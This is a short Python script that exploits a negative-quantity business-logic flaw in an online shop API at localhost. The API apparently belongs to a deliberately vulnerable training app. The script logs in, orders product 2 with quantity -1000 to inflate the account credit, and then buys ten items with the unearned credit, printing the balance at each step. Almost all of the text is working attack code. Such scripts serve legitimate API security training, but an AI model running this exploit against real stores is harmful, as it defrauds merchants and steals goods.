import requests

BASE = "http://localhost:8888"

def login(email, password):
    s = requests.Session()
    r = s.post(f"{BASE}/identity/api/auth/login",
               json={"email": email, "password": password})
    r.raise_for_status()
    token = r.json()["token"]
    return s, token

userA_session, userA_token = login("email", "password") # Replace "email" and "password" with your account credentials

def auth_headers(token, session):
    h = {"Authorization": f"Bearer {token}"}
    csrftoken = session.cookies.get("csrftoken")
    if csrftoken:
        h["X-CSRFToken"] = csrftoken
    return h

r = userA_session.get(f"{BASE}/workshop/api/shop/products",
                      headers=auth_headers(userA_token, userA_session))
r.raise_for_status()
balance_before = r.json()["credit"]
print("Balance before:", balance_before)

order_payload = {"product_id": 2, "quantity": -1000}
r = userA_session.post(f"{BASE}/workshop/api/shop/orders",
                       json=order_payload,
                       headers=auth_headers(userA_token, userA_session))
r.raise_for_status()
balance_after = r.json()["credit"]
print("Balance after payload:", balance_after)
print("Difference:", balance_after - balance_before)

confirm_payload = {"product_id": 2, "quantity": 10}
r = userA_session.post(f"{BASE}/workshop/api/shop/orders",
                       headers=auth_headers(userA_token, userA_session),
                       json=confirm_payload)
r.raise_for_status()
final_balance = r.json()["credit"]
print("Balance after free purchase:", final_balance)
